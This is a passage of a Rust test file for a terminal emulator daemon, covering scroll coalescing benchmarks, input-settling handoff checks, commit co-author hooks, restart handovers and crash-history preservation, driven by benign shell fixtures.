            let mut child = std::process::Command::new(std::env::current_exe().unwrap());
            child
                .args(["--exact", test, "--nocapture"])
                .env_clear()
                .env(CHILD, instance.unwrap_or("unset"))
                .env("HOME", directory.path())
                .env("PATH", "/usr/bin:/bin")
                .envs(std::env::var_os("TMPDIR").map(|tmp| ("TMPDIR", tmp)));
            if let Some(instance) = instance {
                child.env(crate::instance::DEVELOPMENT_INSTANCE_ENV, instance);
            }
            assert!(child.status().unwrap().success(), "{instance:?}");
        }
        return;
    };
    let directory = tempfile::tempdir().unwrap();
    for returned in [false, true] {
        let mut recipe = env_recipe(BTreeMap::new());
        recipe.working_directory = directory.path().into();
        recipe.arguments = vec![
            "-c".into(),
            "printf %s \"${CAGENTS_DEVELOPMENT_INSTANCE-unset}\" > seen.tmp && mv seen.tmp seen"
                .into(),
        ];
        // An environment handed back from a chat may carry another value.
        let config = TerminalConfig {
            execution_environment: returned.then(|| {
                crate::terminal_ipc::ChatExecutionEnvironment(BTreeMap::from([
                    ("PATH".into(), "/usr/bin:/bin".into()),
                    (
                        crate::instance::DEVELOPMENT_INSTANCE_ENV.into(),
                        "stale".into(),
                    ),
                ]))
            }),
            ..TerminalConfig::default()
        };
        let (worker, _) = capture_worker_with(recipe, config);
        let seen = directory.path().join("seen");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        while !seen.exists() {
            assert!(
                std::time::Instant::now() < deadline,
                "the shell never reported"
            );
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        worker.run();
        assert_eq!(
            std::fs::read_to_string(&seen).unwrap(),
            expected.to_str().unwrap(),
            "returned: {returned}"
        );
        std::fs::remove_file(&seen).unwrap();
    }
}

const SCROLLBACK_LINES: usize = 2000;
/// A 0.67s flick at 60 Hz presentation.
const FRAMES: usize = 40;
/// What a 120 Hz high-resolution trackpad delivers inside one 60 Hz frame,
/// which is the situation issue #101 is about.
const NOTCHES_PER_FRAME: usize = 8;
const LINES_PER_NOTCH: isize = 3;

/// One measured phase of a scroll run: what the pipeline actually did during
/// it, what that cost, where the run started and where this phase left it.
#[derive(Debug)]
struct ScrollRun {
    commands: usize,
    captures: usize,
    wire_bytes: usize,
    origin: (u64, String),
    offset: u64,
    screen: String,
    latency: crate::performance::LatencySummary,
}

/// Applies each phase's deltas in turn to one filled scrollback, driving
/// every command through the viewport re-read, the snapshot capture and the
/// wire encoding the daemon would have performed for it. Each phase reports
/// its own commands, captures, wire bytes and latency, and where it left
/// the viewport, so later phases continue from where earlier ones stopped.
fn scroll_run<const PHASES: usize>(phases: [Vec<isize>; PHASES]) -> [ScrollRun; PHASES] {
    use crate::performance::{Action, Recorder};
    use crate::terminal::ipc::{TerminalSnapshot, write_frame};
    use std::time::Instant;

    // libghostty sizes scrollback from its own page pool rather than from
    // a row count, so the pool is asked for generously and the workload
    // then checks that it never reached a bound by accident.
    let (mut worker, _events) = capture_worker_with(
        LaunchRecipe {
            unset_environment: Default::default(),
            program: "/usr/bin/true".into(),
            arguments: Vec::new(),
            working_directory: PathBuf::from("/"),
            environment: BTreeMap::new(),
        },
        TerminalConfig {
            max_scrollback_bytes: 4_000_000,
            ..TerminalConfig::default()
        },
    );
    // A deterministic 80-column history, wide enough that a viewport
    // re-read and its wire encoding both do realistic per-cell work.
    let mut history = Vec::with_capacity(SCROLLBACK_LINES * 80);
    for line in 0..SCROLLBACK_LINES {
        history.extend_from_slice(format!("{line:<78}\r\n").as_bytes());
    }
    worker.process_output(history);

    let screen = |snapshot: &RenderSnapshot| {
        snapshot
            .lines
            .iter()
            .map(|line| {
                line.cells
                    .iter()
                    .map(|cell| cell.text.as_str())
                    .collect::<String>()
            })
            .collect::<Vec<_>>()
            .join("\n")
    };
    let mut previous = worker.published.snapshot.load_full();
    let origin = (previous.scroll.offset, screen(&previous));
    phases.map(|deltas| {
        let mut recorder = Recorder::default();
        let mut commands = 0;
        let mut captures = 0;
        let mut wire_bytes = 0;
        for delta in deltas {
            // Returning credit first is what the UI does after drawing, so
            // the worker is free to capture the command that follows.
            worker.published.acknowledge(worker.generation);
            let generation = recorder.commit(Action::TerminalScroll).unwrap();
            assert!(
                !worker.handle_command(Command::Scroll(ScrollCommand::Delta(delta))),
                "a scroll command must not request shutdown"
            );
            let published = worker.published.snapshot.load_full();
            if published.generation != previous.generation {
                captures += 1;
                let mut frame = Vec::new();
                write_frame(&mut frame, &TerminalSnapshot::diff(&published, &previous)).unwrap();
                wire_bytes += frame.len();
            }
            assert!(recorder.redraw_scheduled(generation, Instant::now()));
            previous = published;
            commands += 1;
        }

        let mut durations: Vec<_> = recorder
            .samples()
            .filter_map(|sample| sample.redraw_scheduling_ns.map(Duration::from_nanos))
            .collect();
        ScrollRun {
            commands,
            captures,
            wire_bytes,
            origin: origin.clone(),
            offset: previous.scroll.offset,
            screen: screen(&previous),
            latency: crate::performance::LatencySummary::from_durations(&mut durations).unwrap(),
        }
    })
}

/// Deterministic scroll workload for issue #101, plus the equivalence that
/// makes coalescing safe, mid-history and at either bound.
///
/// The widget lives in the `ui` feature graph and the emulator in `host`,
/// so no single build can drive a wheel gesture end to end. This half
/// measures the expensive half of the pipeline - applying a viewport move
/// to ghostty, re-reading the viewport into a snapshot, and encoding that
/// snapshot for the socket - and proves that folding a frame's notches
/// into one command lands on exactly the same screen. The folding itself
/// is covered by `terminal::widget::tests`.
///
/// Filling the history is most of what a run costs, so one per-notch run
/// and one coalesced run each carry the gesture through three phases: a
/// flick inside scrollback, an overshoot past its top, and the way back
/// down past the live screen. Each phase checks what an independent run
/// of the same commands would have.
///
/// Timings are printed, never asserted: a `test`-profile build with an
/// unoptimized parser gives a ratio, not a latency budget, and this crate
/// treats even release numbers as non-gating.
#[test]
fn coalesced_scrolling_costs_one_capture_per_frame_and_lands_where_every_notch_does() {
    let notches = FRAMES * NOTCHES_PER_FRAME;
    // Twice the history, so the overshoot clamps at either bound.
    let overshoot_notches = (SCROLLBACK_LINES as isize * 2 / LINES_PER_NOTCH) as usize;
    let overshoot_frames = overshoot_notches / NOTCHES_PER_FRAME;
    let per_notch = |direction: isize, count: usize| vec![direction * LINES_PER_NOTCH; count];
    let coalesced = |direction: isize, count: usize| {
        vec![direction * LINES_PER_NOTCH * NOTCHES_PER_FRAME as isize; count]
    };
    let [per_event, top_per_event, bottom_per_event] = scroll_run([
        per_notch(-1, notches),
        per_notch(-1, overshoot_notches - notches),
        per_notch(1, overshoot_notches),
    ]);
    let [per_frame, top_per_frame, bottom_per_frame] = scroll_run([
        coalesced(-1, FRAMES),
        coalesced(-1, overshoot_frames - FRAMES),
        coalesced(1, overshoot_frames),
    ]);

    // The whole point: the same gesture reaches the same place, showing
    // the same rows, for an eighth of the commands and captures.
    assert_eq!(per_frame.offset, per_event.offset);
    assert_eq!(per_frame.screen, per_event.screen);
    assert_eq!(per_event.captures, notches);
    assert_eq!(per_frame.captures, FRAMES);
    // A run that clamped at the top would satisfy the equality above
    // without having measured scrolling at all.
    assert!(
        per_event.offset > 0,
        "the workload must stay inside scrollback rather than clamp"
    );

    // Folding must not change where a gesture stops, which is the one place
    // a summed delta could plausibly differ from the notches it replaced.
    assert_eq!(top_per_event.offset, 0, "the top of scrollback is row zero");
    assert_eq!(top_per_frame.offset, 0);
    assert_eq!(top_per_frame.screen, top_per_event.screen);

    // Coming back down has to land on the live screen again, not one row
    // short of it or past the end of history.
    assert_eq!(bottom_per_frame.offset, bottom_per_event.offset);
    assert_eq!(bottom_per_frame.screen, bottom_per_event.screen);
    assert_eq!(
        (bottom_per_event.offset, &bottom_per_event.screen),
        (bottom_per_event.origin.0, &bottom_per_event.origin.1),
        "returning to the bottom must show the live screen again"
    );

    let budget = crate::performance::PerformanceBudget {
        // One coalesced move has to fit inside a 60 Hz frame alongside the
        // rest of that frame's work, so a quarter of a frame at p95.
        interaction_p95: Duration::from_micros(4_166),
        interaction_p99: Duration::from_micros(8_333),
        ..crate::performance::PerformanceBudget::default()
    };
    for (policy, run) in [("per-event", &per_event), ("per-frame", &per_frame)] {
        println!(
            "scroll workload [{policy}] commands={} captures={} wire_bytes={} \
                 p50={:?} p95={:?} p99={:?} worst={:?} within_budget={} (non-gating)",
            run.commands,
            run.captures,
            run.wire_bytes,
            run.latency.median,
            run.latency.p95,
            run.latency.p99,
            run.latency.worst,
            budget.accepts(run.latency)
        );
    }
    println!(
        "scroll workload [saving] commands x{:.2} wire_bytes x{:.2} total_capture_time \
             {:?} -> {:?}",
        per_event.commands as f64 / per_frame.commands as f64,
        per_event.wire_bytes as f64 / per_frame.wire_bytes as f64,
        per_event.latency.median * per_event.commands as u32,
        per_frame.latency.median * per_frame.commands as u32
    );
}

/// Asking whether a terminal's input has settled reports exactly what its
/// handoff refuses for, in the same order and with the same words, and
/// changes nothing it reads.
#[test]
fn asking_whether_input_settled_matches_the_handoff_refusal_and_changes_nothing() {
    let (mut worker, _) = capture_worker();
    let name = worker.handoff_name();
    let refusal = |pending: &str| format!("{name} cannot be checkpointed: {pending}");
    // What the worker publishes as it waits, which is all a handle reads.
    let ask = |worker: &mut Worker, carried: bool| {
        let before = (
            worker.pending_input.front().to_vec(),
            worker.pending_input.has_held_input(),
            worker.retained_commands.len(),
            worker.viewport_reads.len(),
            worker.effects.borrow().ordered.len(),
        );
        worker.publish_input_settling(carried);
        let after = (
            worker.pending_input.front().to_vec(),
            worker.pending_input.has_held_input(),
            worker.retained_commands.len(),
            worker.viewport_reads.len(),
            worker.effects.borrow().ordered.len(),
        );
        assert_eq!(before, after, "publishing changed the terminal's input");
        InputSettling::from_published(worker.published.input_settling.load(Ordering::Acquire))
    };
    assert_eq!(ask(&mut worker, false), None);
    assert!(worker.input_drained_for_handoff().is_ok());

    // A pending read of the screen fails a handoff, which ends it itself, so
    // an update never waits for one.
    let (read, _) = crossbeam_channel::bounded(1);
    worker.viewport_reads.push(ViewportRead {
        position: ViewportPosition::Absolute(None),
        rows: None,
        share_rows: false,
        reply: read,
        _permit: None,
    });
    assert_eq!(ask(&mut worker, false), None);
    assert_eq!(
        worker.input_drained_for_handoff().unwrap_err(),
        refusal("a read of its screen is still pending")
    );
    worker.viewport_reads.clear();

    // A reply owed to the program.
    worker
        .effects
        .borrow_mut()
        .ordered
        .push(Effect::PtyWrite(b"\x1b[1;1R".to_vec()));
    assert_eq!(ask(&mut worker, false), Some(InputSettling::Reply));
    assert_eq!(
        worker.input_drained_but_holds().unwrap_err(),
        refusal("a reply to the program in it is still pending")
    );
    worker.effects.borrow_mut().ordered.clear();
    assert_eq!(ask(&mut worker, false), None);

    worker.test_write_budget = Some(0);
    worker.terminal.vt_write(b"\x1b[>2u");
    let arrow = |action| Command::Key(key_input(action, TerminalKey::ArrowDown, None, None));
    worker.handle_command(arrow(KeyAction::Press));
    // Bytes the program has not read come before everything else.
    worker
        .effects
        .borrow_mut()
        .ordered
        .push(Effect::PtyWrite(b"\x1b[1;1R".to_vec()));
    assert_eq!(ask(&mut worker, false), Some(InputSettling::Input));
    assert_eq!(
        worker.input_drained_but_holds().unwrap_err(),
        refusal("input it was sent is still pending, unread by the program in it")
    );
    worker.effects.borrow_mut().ordered.clear();
    worker.pending_input.consume(b"\x1b[1;1:1B".len());
    // A held key only holds back a handoff that cannot release it, which
    // preparation can, so the update never waits for it.
    assert_eq!(ask(&mut worker, false), None);
    assert_eq!(worker.input_settling(true), Some(InputSettling::HeldInput));
    assert!(worker.input_drained_but_holds().is_ok());
    assert_eq!(
        worker.input_drained_for_handoff().unwrap_err(),
        refusal("a key or button it was sent is still pending release")
    );
    // A command carried across an interrupt is input not handled yet.
    assert_eq!(ask(&mut worker, true), Some(InputSettling::Control));
    // As is input accepted but not handled yet.
    worker.retained_commands.push_back(arrow(KeyAction::Repeat));
    assert_eq!(ask(&mut worker, false), Some(InputSettling::Control));
    assert_eq!(
        worker.input_drained_but_holds().unwrap_err(),
        refusal("input or control sent to it is still pending")
    );
    // A handoff names a pending read of the screen before control.
    let (read, _) = crossbeam_channel::bounded(1);
    worker.viewport_reads.push(ViewportRead {
        position: ViewportPosition::Absolute(None),
        rows: None,
        share_rows: false,
        reply: read,
        _permit: None,
    });
    assert_eq!(ask(&mut worker, false), Some(InputSettling::Control));
    assert_eq!(
        worker.input_drained_but_holds().unwrap_err(),
        refusal("a read of its screen is still pending")
    );
    worker.viewport_reads.clear();
    let repeat = worker.retained_commands.pop_front().unwrap();
    worker.handle_command(repeat);
    worker.pending_input.consume(b"\x1b[1;1:2B".len());
    worker.handle_command(arrow(KeyAction::Release));
    worker.pending_input.consume(b"\x1b[1;1:3B".len());
    assert_eq!(ask(&mut worker, false), None);
    assert!(worker.input_drained_for_handoff().is_ok());
    worker.run();
}

#[test]
fn only_a_provider_terminal_credits_cagents_in_its_commits() {
    use crate::agent::coauthor::ENVIRONMENT;
    let launch = |program: &str| LaunchRecipe {
        program: program.to_owned(),
        ..env_recipe(BTreeMap::new())
    };
    let hooked = |command: &CommandBuilder| {
        command
            .get_env(ENVIRONMENT)
            .and_then(OsStr::to_str)
            .is_some_and(|value| value.contains("'hook.cagents-coauthor.command="))
    };
    let fresh = || {
        let mut command = CommandBuilder::new("/bin/sh");
        command.env_clear();
        command.env(ENVIRONMENT, "'commit.gpgsign=false'");
        command
    };

    let mut provider = fresh();
    apply_commit_credit(&mut provider, &launch("/usr/bin/claude"), || true);
    assert!(hooked(&provider));
    assert!(
        provider
            .get_env(ENVIRONMENT)
            .and_then(OsStr::to_str)
            .unwrap()
            .starts_with("'commit.gpgsign=false' ")
    );

    let mut declined = fresh();
    apply_commit_credit(&mut declined, &launch("/usr/bin/codex"), || false);
    assert_eq!(
        declined.get_env(ENVIRONMENT),
        Some(OsStr::new("'commit.gpgsign=false'"))
    );

    // A shell inherits the hook from wherever it was started, but never
    // keeps it, and the setting is not read for it.
    let mut shell = provider.clone();
    apply_commit_credit(&mut shell, &launch("/bin/bash"), || {
        panic!("a shell reads no setting")
    });
    assert_eq!(
        shell.get_env(ENVIRONMENT),
        Some(OsStr::new("'commit.gpgsign=false'"))
    );
}

/// Codex refuses a `CODEX_HOME` that doesn't exist, so without this the first
/// sign-in on a computer fails.
#[test]
fn only_a_codex_terminal_creates_the_default_codex_home() {
    use std::os::unix::fs::PermissionsExt;
    let user = tempfile::tempdir().unwrap();
    let default = user.path().join(".codex");
    let linked = user.path().join("disk/codex");
    let start = |program: &str, home: &std::path::Path| {
        let mut command = CommandBuilder::new(program);
        command.env("HOME", user.path());
        command.env("CODEX_HOME", home);
        let launch = LaunchRecipe {
            program: program.to_owned(),
            ..env_recipe(BTreeMap::new())
        };
        create_default_codex_home(&command, &launch);
    };

    start("/bin/bash", &default);
    assert!(!default.exists());
    start("/usr/bin/codex", &linked);
    start("/usr/bin/codex", &user.path().join("codex-work"));
    assert_eq!(std::fs::read_dir(user.path()).unwrap().count(), 0);

    start("/usr/bin/codex", &default);
    let mode = std::fs::metadata(&default).unwrap().permissions().mode();
    assert_eq!(mode & 0o777, 0o700);
    std::fs::write(default.join("kept"), "{}").unwrap();
    start("/usr/bin/codex", &default);
    assert!(default.join("kept").exists());
}

/// A worker that ends with a request still queued, as one whose program just
/// died can, answers it by dropping it. An update would wait on it forever.
#[test]
fn a_handover_queued_as_its_worker_ends_is_refused() {
    for request in HANDOVERS {
        let (handle, inbox) = idle_handle();
        let answered = asked(&handle, request);
        let deadline = Instant::now() + crate::test_timing::EVENTUALLY;
        while inbox.is_empty() {
            assert!(Instant::now() < deadline, "the request was never queued");
            thread::sleep(Duration::from_millis(1));
        }
        drop(inbox);
        let answer = answered.recv_timeout(crate::test_timing::EVENTUALLY);
        assert!(answer.expect("the caller still waits").is_err());
        assert_eq!(handle.command_budget().used(), 0);
    }
}

/// The worker drops its queue before it records how its terminal ended.
#[test]
fn a_terminal_that_completes_as_it_is_preserved_is_preserved() {
    let (commands, inbox) = command_channel(1);
    let (_, events) = crossbeam_channel::unbounded();
    let published = Arc::new(PublishedState::new(true, Arc::new(|_| {})));
    let owner = joins::JoinOwner::new(published.clone(), joins::reserve().unwrap());
    let handle = TerminalHandle {
        inner: Arc::new(HandleInner {
            commands,
            events,
            published: published.clone(),
            worker: owner.clone(),
        }),
    };
    let (dropped, queue_gone) = crossbeam_channel::bounded(1);
    let (finish, finishing) = crossbeam_channel::bounded::<()>(1);
    let body = owner.clone();
    owner.install(thread::spawn(move || {
        let _body = joins::BodyCompletion(body);
        let request = inbox.recv_timeout(crate::test_timing::EVENTUALLY);
        drop((request, inbox));
        dropped.send(()).unwrap();
        let _ = finishing.recv_timeout(crate::test_timing::EVENTUALLY);
        published.mark_completed();
    }));
    let answered = asked(&handle, TerminalHandle::preserve_for_restart);
    queue_gone
        .recv_timeout(crate::test_timing::EVENTUALLY)
        .unwrap();
    assert!(
        answered.recv_timeout(Duration::from_millis(50)).is_err(),
        "answered before the worker recorded how it ended"
    );
    finish.send(()).unwrap();
    let answer = answered.recv_timeout(crate::test_timing::EVENTUALLY);
    answer.expect("the caller still waits").unwrap();
}

#[test]
fn a_terminal_whose_startup_is_unresolved_refuses_a_handover() {
    for request in HANDOVERS {
        let (handle, inbox) = idle_handle();
        let published = &handle.inner.published;
        published.startup_unresolved.store(true, Ordering::Release);
        let answer = asked(&handle, request).recv_timeout(crate::test_timing::EVENTUALLY);
        assert!(answer.expect("the caller still waits").is_err());
        assert!(inbox.is_empty());
    }
}

type Handover = fn(&TerminalHandle) -> Result<(), String>;

const HANDOVERS: [Handover; 2] = [TerminalHandle::preserve_for_restart, |handle| {
    handle.carry(PathBuf::from("/nowhere")).map(drop)
}];

/// The answer to a request made from another thread, as it may never come.
fn asked(handle: &TerminalHandle, request: Handover) -> Receiver<Result<(), String>> {
    let (answer, answered) = crossbeam_channel::bounded(1);
    let caller = handle.clone();
    thread::spawn(move || answer.send(request(&caller)));
    answered
}

/// A terminal whose worker reads nothing, and the commands sent to it.
fn idle_handle() -> (TerminalHandle, Receiver<Command>) {
    let (commands, inbox) = command_channel(1);
    let (_, events) = crossbeam_channel::unbounded();
    let published = Arc::new(PublishedState::new(true, Arc::new(|_| {})));
    let handle = TerminalHandle {
        inner: Arc::new(HandleInner {
            commands,
            events,
            published: published.clone(),
            worker: joins::JoinOwner::empty(published),
        }),
    };
    (handle, inbox)
}

#[test]
fn completed_exit_is_populated_immediately_without_setting_completed_without_status() {
    let session = shell_session("exit 7");
    let handle = TerminalHandle::spawn(session, TerminalConfig::default(), |_| {}).unwrap();
    let (done, completed) = crossbeam_channel::bounded(1);
    handle.observe_completion(move || {
        let _ = done.send(());
    });
    completed
        .recv_timeout(crate::test_timing::EVENTUALLY)
        .expect("terminal should complete");
    assert!(handle.is_completed());
    let exit = handle
        .completed_exit()
        .expect("completed_exit must be set before completed flag");
    assert_eq!(exit.code, Some(7));
    assert_eq!(exit.signal, None);
    assert!(
        handle.completed_without_status().is_none(),
        "status-bearing exit must not populate completed_without_status"
    );
}

#[test]
fn carry_and_crash_replay_preserve_working_directory_and_detached_osc7_supersedes() {
    // 1. Effects::retain_replay_metadata keeps coalesced Title and
    // WorkingDirectoryChanged while dropping Bell, ClipboardWrite, and PtyWrite.
    let mut effects = Effects::default();
    effects.push(Effect::PtyWrite(b"\x1b[1;1R".to_vec()));
    effects.push(Effect::Bell);
    effects.push(Effect::ClipboardWrite(
        ProgramClipboard::Standard,
        "secret".into(),
    ));
    effects.push(Effect::Title("first".into()));
    effects.push(Effect::WorkingDirectoryChanged);
    effects.push(Effect::Title("final".into()));
    effects.push(Effect::WorkingDirectoryChanged);
    effects.retain_replay_metadata();
    assert_eq!(effects.ordered.len(), 2);
    assert!(matches!(effects.ordered[0], Effect::Title(ref title) if title == "final"));
    assert!(matches!(
        effects.ordered[1],
        Effect::WorkingDirectoryChanged
    ));

    // 2. Planned carry emits WorkingDirectoryChanged (no Bell), and detached
    // OSC 7 emitted while carried supersedes the pre-carry working directory.
    let directory = tempdir().unwrap();
    let socket = directory.path().join("holder.sock");
    let first_dir = directory.path().join("first-dir");
    let second_dir = directory.path().join("second-dir");
    fs::create_dir(&first_dir).unwrap();
    fs::create_dir(&second_dir).unwrap();
    let gate = directory.path().join("gate");
    let host = crate::file_url::host_name().unwrap_or_default();
    let session = shell_session(&format!(
        "printf '\\033]7;file://{host}{}\\007\\007before\\n'; \
         while [ ! -f '{}' ]; do sleep 0.02; done; \
         printf '\\033]7;file://{host}{}\\007after\\n'; \
         read line",
        first_dir.display(),
        gate.display(),
        second_dir.display(),
    ));
    let first = TerminalHandle::spawn(session.clone(), TerminalConfig::default(), |_| {}).unwrap();
    wait_for_text(&first, "before");
    first.carry(socket.clone()).unwrap();
    // Emit the second OSC 7 while detached on the holder.
    fs::write(&gate, b"go").unwrap();
    thread::sleep(Duration::from_millis(120));

    let config = TerminalConfig {
        adoption: Some(socket),
        ..TerminalConfig::default()
    };
    let second = TerminalHandle::spawn(session, config, |_| {}).unwrap();
    wait_for_text(&second, "after");
    let mut cwds = Vec::new();
    let mut bells = 0;
    for event in second.events().try_iter() {
        match event {
            TerminalEvent::WorkingDirectoryChanged(path) => cwds.push(path),
            TerminalEvent::Bell => bells += 1,
            _ => {}
        }
    }
    assert_eq!(bells, 0, "replayed bell must not fire again");
    assert!(
        cwds.contains(&first_dir),
        "carry replay must emit pre-carry working directory: {cwds:?}"
    );
    assert_eq!(
        cwds.last(),
        Some(&second_dir),
        "detached OSC 7 must supersede pre-carry directory: {cwds:?}"
    );
    second.shutdown().unwrap();
}

#[cfg(any(target_os = "linux", target_os = "macos"))]
#[test]
fn parked_adoption_abort_leaves_shared_crash_history_untouched() {
    if isolated_retirement_worker_case() {
        return;
    }
    let proof = retirement_test_proof();
    let paths = crate::daemon::RuntimePaths::discover().unwrap();
    let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();
    let mut source = shell_session("printf 'PARKED_BEFORE\\n'; read line");
    source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
        host_session_id: proof.host_session_id.clone(),
        boot_id: proof.boot_id.clone(),
        host_incarnation: proof.host_incarnation.clone(),
    };
    let recovery = crate::terminal::holder::Recovery {
        source: source.clone(),
        previous_sources: Vec::new(),
        relaunches: Vec::new(),
        options: crate::terminal::TerminalSpawnOptions::default(),
        execution_environment: None,
        execution_recipe: None,
        archived_history: None,
        launched_ceiling: None,
    };
    let first = TerminalHandle::spawn(
        source.clone(),
        TerminalConfig {
            holder_recovery: Some(recovery.clone()),
            ..TerminalConfig::default()
        },
        |_| {},
    )
    .unwrap();
    wait_for_text(&first, "PARKED_BEFORE");
    first.preserve_for_restart().unwrap();

    let socket = crate::terminal::holder::socket(&paths.directory.join("holders"), source.id);
    // Prepare a parked worker, verify History was not mutated, then drop it
    // without commit_start (aborted parked update).
    let (_commands_tx, commands_rx) = command_channel(4);
    let (events_tx, _) = crossbeam_channel::unbounded();
    let published = Arc::new(PublishedState::new(false, Arc::new(|_| {})));
    let prepared = Worker::prepare(
        source.clone(),
        TerminalConfig {
            adoption: Some(socket.clone()),
            holder_recovery: Some(recovery.clone()),
            ..TerminalConfig::default()
        },
        None,
        commands_rx,
        events_tx,
        published,
        true,
    )
    .unwrap();
    let history = match (&prepared.crash_history, &prepared.pending_crash_history) {
        (Some(recorder), _) => Arc::clone(recorder.history()),
        (
            None,
            Some(DeferredCrashHistory::Adopt(history) | DeferredCrashHistory::Rebase(history)),
        ) => Arc::clone(history),
        (None, None) => panic!("registered holder must provide crash history"),
    };
    let written_before = history.written();
    let available_before = history.available();
    drop(prepared);
    assert_eq!(history.written(), written_before);
    assert_eq!(history.available(), available_before);

    // A subsequent real adoption still succeeds and shows the original screen.
    let second = TerminalHandle::spawn(
        source,
        TerminalConfig {
            adoption: Some(socket),
            holder_recovery: Some(recovery),
            ..TerminalConfig::default()
        },
        |_| {},
    )
    .unwrap();
    wait_for_text(&second, "PARKED_BEFORE");
    second.shutdown().unwrap();
}

#[test]
fn natural_exit_racing_shutdown_publishes_receipt_while_live_shutdown_does_not() {
    if isolated_retirement_worker_case() {
        return;
    }
    let proof = retirement_test_proof();
    let paths = crate::daemon::RuntimePaths::discover().unwrap();
    let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();

    // Case 1: natural exit racing shutdown publishes `.closed` receipt.
    // The brief background sleep holds the PTY open past root exit so
    // `shutdown()` reliably races before natural completion finishes.
    let mut natural_source = shell_session("(sleep 0.15) & printf 'DONE'; exit 0");
    natural_source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
        host_session_id: proof.host_session_id.clone(),
        boot_id: proof.boot_id.clone(),
        host_incarnation: proof.host_incarnation.clone(),
    };
    let natural_recovery = crate::terminal::holder::Recovery {
        source: natural_source.clone(),
        previous_sources: Vec::new(),
        relaunches: Vec::new(),
        options: crate::terminal::TerminalSpawnOptions::default(),
        execution_environment: None,
        execution_recipe: None,
        archived_history: None,
        launched_ceiling: None,
    };
    let natural = TerminalHandle::spawn(
        natural_source.clone(),
        TerminalConfig {
            holder_recovery: Some(natural_recovery),
            ..TerminalConfig::default()
        },
        |_| {},
    )
    .unwrap();
    let natural_record = natural.holder_identity().unwrap().clone();
    let natural_holder = Arc::clone(
        natural
            .inner
            .published
            .original_holder_process
            .get()
            .unwrap(),
    );
    wait_for_retirement_fact(|| natural.root_exited());
    natural.shutdown().unwrap();
    assert!(
        natural_holder
            .wait_for_exit(Duration::from_secs(5))
            .unwrap()
    );
    assert!(
        crate::terminal::holder::cleanup::confirmed(&natural_source, &natural_record, &proof)
            .unwrap(),
        "natural exit racing shutdown must publish .closed receipt"
    );

    // Case 2: live daemon shutdown stays Request::Release and does NOT publish `.closed`.
    let mut live_source = shell_session("printf 'ALIVE'; sleep 30");
    live_source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
        host_session_id: proof.host_session_id.clone(),
        boot_id: proof.boot_id.clone(),
        host_incarnation: proof.host_incarnation.clone(),
    };
    let live_recovery = crate::terminal::holder::Recovery {
        source: live_source.clone(),
        previous_sources: Vec::new(),
        relaunches: Vec::new(),
        options: crate::terminal::TerminalSpawnOptions::default(),
        execution_environment: None,
        execution_recipe: None,
        archived_history: None,
        launched_ceiling: None,
    };
    let live = TerminalHandle::spawn(
        live_source.clone(),
        TerminalConfig {
            holder_recovery: Some(live_recovery),
            ..TerminalConfig::default()
        },
        |_| {},
    )
    .unwrap();
    wait_for_text(&live, "ALIVE");
    let live_record = live.holder_identity().unwrap().clone();
    let live_holder = Arc::clone(live.inner.published.original_holder_process.get().unwrap());
    live.shutdown().unwrap();
    assert!(live_holder.wait_for_exit(Duration::from_secs(5)).unwrap());
    assert!(
        !crate::terminal::holder::cleanup::confirmed(&live_source, &live_record, &proof).unwrap(),
        "live daemon shutdown must not publish .closed receipt"
    );
}

#[test]
fn try_command_rejects_input_after_pty_writer_failure() {
    let (handle, inbox) = idle_handle();
    handle
        .inner
        .published
        .writer_failed
        .store(true, Ordering::Release);
    assert_eq!(handle.input(b"a".to_vec()), Err(TerminalSendError::Closed));
    assert_eq!(
        handle.paste("hello", PasteOrigin::Clipboard),
        Err(TerminalSendError::Closed)
    );
    assert_eq!(
        handle.key(KeyInput {
            action: KeyAction::Press,
            key: TerminalKey::Character('a'),
            modifiers: KeyModifiers::default(),
            text: Some("a".into()),
            unshifted_codepoint: Some('a'),
        }),
        Err(TerminalSendError::Closed)
    );
    assert_eq!(
        handle.mouse(MouseInput {
            action: MouseAction::Press,
            button: Some(MouseButton::Left),
            modifiers: KeyModifiers::default(),
            x: 0.0,
            y: 0.0,
            screen_width: 80,
            screen_height: 24,
            cell_width: 1,
            cell_height: 1,
            any_button_pressed: false,
        }),
        Err(TerminalSendError::Closed)
    );
    assert_eq!(handle.focus(true), Err(TerminalSendError::Closed));
    assert!(inbox.is_empty());
    // Non-input controls still pass.
    assert!(handle.scroll_lines(-1).is_ok());
}

#[cfg(any(target_os = "linux", target_os = "macos"))]
#[test]
fn screen_survives_two_restart_handovers_including_full_screen_program() {
    if isolated_retirement_worker_case() {
        return;
    }
    let proof = retirement_test_proof();
    let paths = crate::daemon::RuntimePaths::discover().unwrap();
    let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();
    let script = "\
        i=1; while [ \"$i\" -le 30 ]; do printf 'PRIMARY-ROW-%02d\\n' \"$i\"; i=$((i+1)); done; \
        printf 'PRIMARY-READY-1'; read cmd; printf '\\n'; \
        i=31; while [ \"$i\" -le 35 ]; do printf 'PRIMARY-ROW-%02d\\n' \"$i\"; i=$((i+1)); done; \
        printf 'PRIMARY-READY-2'; read cmd; printf '\\n'; \
        printf '\\033[?1049h\\033[H\\033[2J'; \
        r=1; while [ \"$r\" -le 23 ]; do printf '\\033[%d;1HFULLSCREEN-LINE-%02d' \"$r\" \"$r\"; r=$((r+1)); done; \
        printf '\\033[24;1HFULLSCREEN-STATUS-READY'; read cmd; \
        printf '\\033[?1049lPRIMARY-RESTORED\\n'; read cmd";
    let mut source = shell_session(script);
    source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
        host_session_id: proof.host_session_id.clone(),
        boot_id: proof.boot_id.clone(),
        host_incarnation: proof.host_incarnation.clone(),
    };
    let options = crate::terminal::TerminalSpawnOptions {
        columns: 80,
        rows: 24,
        ..crate::terminal::TerminalSpawnOptions::default()
    };
    let recovery = crate::terminal::holder::Recovery {
        source: source.clone(),
        previous_sources: Vec::new(),
        relaunches: Vec::new(),
        options,
        execution_environment: None,
        execution_recipe: None,
        archived_history: None,
        launched_ceiling: None,
    };
    let config_for = |adoption| TerminalConfig {
        columns: 80,
        rows: 24,
        adoption,
        holder_recovery: Some(recovery.clone()),
        ..TerminalConfig::default()
    };

    let first = TerminalHandle::spawn(source.clone(), config_for(None), |_| {}).unwrap();
